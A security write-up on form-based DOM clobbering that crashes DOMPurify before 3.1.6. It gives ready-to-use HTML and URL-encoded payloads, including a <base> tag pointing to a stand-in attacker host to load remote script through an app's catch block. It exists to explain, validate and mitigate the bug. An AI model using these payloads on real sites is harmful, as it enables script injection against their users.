# DOMPurify Uncaught Error via Form-Based DOM Clobbering

Fixed: DOMPurify 3.1.6

**Severity:** P2 (exploitable error handler enables script injection); P3/informational with no exploitable error handler.

## Overview

Form-based DOM clobbering causes `DOMPurify.sanitize()` to throw uncaught error. Clobbering `parentNode`, `nodeName`, `remove` properties on `<form>` → internal `_forceRemove` fails accessing clobbered properties instead of real DOM methods. Useful when app wraps `DOMPurify.sanitize()` in `try/catch` whose `catch` performs exploitable operation (dynamic script injection).

Not a sanitizer bypass — no unsanitized HTML passes through. Sanitization crashes; the crash itself is the attack primitive.

## Indicators of Vulnerability

- App uses DOMPurify < 3.1.6
- `DOMPurify.sanitize()` called inside `try/catch`
- `catch` performs sensitive operation (script loading, innerHTML write, `eval`)
- `catch` loads scripts using relative URLs (susceptible to `<base>` hijack)
- Missing `base-uri` CSP directive
- Implicit global variables in app logic without `var`/`let`/`const` (clobberable via DOM IDs)

## How Crash Works

DOMPurify's `_isClobbered()` detects clobbered form:

```javascript
const _isClobbered = function (elm) {
    return (
        elm instanceof HTMLFormElement &&
        (typeof elm.nodeName !== 'string' ||
         typeof elm.removeChild !== 'function' ||
         !(elm.attributes instanceof NamedNodeMap) ||
         typeof elm.removeAttribute !== 'function' ||
         typeof elm.setAttribute !== 'function')
    );
};
```

Clobbered form detected → `_forceRemove()` called:

```javascript
const _forceRemove = function (node) {
    try {
        node.parentNode.removeChild(node);  // uses clobbered parentNode!
    } catch (_) {
        node.remove();  // fallback also clobbered!
    }
};
```

Named `<input>` children inside `<form>` override form's own properties:

1. `node.parentNode` clobbered by `<input name=parentNode>` → returns input instead of real parent
2. `removeChild(node)` on input throws `NotFoundError`
3. Catch calls `node.remove()` — clobbered by `<input name=remove>`
4. Calling HTMLInputElement as function throws `TypeError` — **uncaught**, propagates out of `DOMPurify.sanitize()`

## Core Payload

```html
<form>
  <input name=nodeName>
  <input name=parentNode>
  <input name=remove>
</form>
```

- `<input name=nodeName>` — trips `_isClobbered()` (`typeof` returns `'object'`, not `'string'`)
- `<input name=parentNode>` — `node.parentNode` returns input instead of real parent
- `<input name=remove>` — `node.remove` returns input instead of `Element.prototype.remove`

## Full Exploit Chain (with Base Tag Hijack)

### Target app pattern

```javascript
// Implicit global — clobberable via DOM ID
if (isDevelopment) {
    enableDebugMode();
}

try {
    const sanitizedMemo = DOMPurify.sanitize(sharedMemo);
    displayElement.innerHTML = sanitizedMemo;
} catch (error) {
    const loggerScript = document.createElement("script");
    loggerScript.src = "./logger.js";  // relative URL — hijackable via <base>
    document.head.appendChild(loggerScript);
}
```

### Gadgets

**Implicit global clobbering:**
```html
<div id=isDevelopment>
```
Sets `window.isDevelopment` to truthy HTMLDivElement.

**Base tag hijack:**
```html
<base href=https://attacker.example.com>
```
Redirects `./logger.js` → `https://attacker.example.com/logger.js`. Crash aborts DOMPurify before `<base>` stripped.

### Combined payload

```html
<div id=isDevelopment>
<base href=https://attacker.example.com>
<form>
  <input name=nodeName>
  <input name=parentNode>
  <input name=remove>
</form>
```

URL-encoded:
```
?memo=%3Cdiv%20id%3DisDevelopment%3E%3Cbase%20href%3D%22https%3A%2F%2Fattacker.example.com%22%3E%20%3Cform%3E%3Cinput%20name%3Dremove%3E%3Cinput%20name%3DremoveChild%3E%3Cinput%20name%3DparentNode%3E
```

### Execution flow

1. Payload written to `sharedMemo`
2. `<div id=isDevelopment>` clobbers implicit global
3. `<base href=...>` written to DOM before sanitization runs
4. `DOMPurify.sanitize()` detects clobbered form, `_forceRemove` throws uncaught `TypeError`
5. App `catch` fires → `<script src="./logger.js">`
6. Browser resolves relative to `https://attacker.example.com` → loads attacker JS
7. XSS achieved

## DOMPurify Fix (3.1.6)

```javascript
// Before (vulnerable): accesses properties on clobbered node
node.parentNode.removeChild(node);
node.remove();

// After (fixed): uses saved prototype methods
const getParentNode = Object.getOwnPropertyDescriptor(Node.prototype, 'parentNode').get;
const { remove } = Element.prototype;
// Apply to node without property access on the node itself
```

## Validation

1. Confirm DOMPurify < 3.1.6 in source, `package.json`, network response
2. Inject minimal crash payload; observe `catch` execution (network tab showing `logger.js` request)
3. Inject full chain; confirm attacker-controlled script execution
4. Check CSP: `base-uri 'self'` blocks `<base>` hijack → reduces to base crash only

**Impact scale:**
- No exploitable error handler: informational / P3
- Error handler logs to console only: P3
- Error handler loads relative script, no `base-uri` CSP: P2

## Key Takeaways

- Crashes vs bypasses DOMPurify — no malicious HTML passes through; crash = primitive
- Exploitability entirely dependent on `catch` block behavior
- Form-based clobbering distinct from document-level: `<input name=X>` inside `<form>` overrides form's own named properties, not `window`
- `base-uri 'self'` CSP neutralizes `<base>` hijack component
- Avoid sensitive operations in `catch` blocks receiving sanitizer failures from attacker input
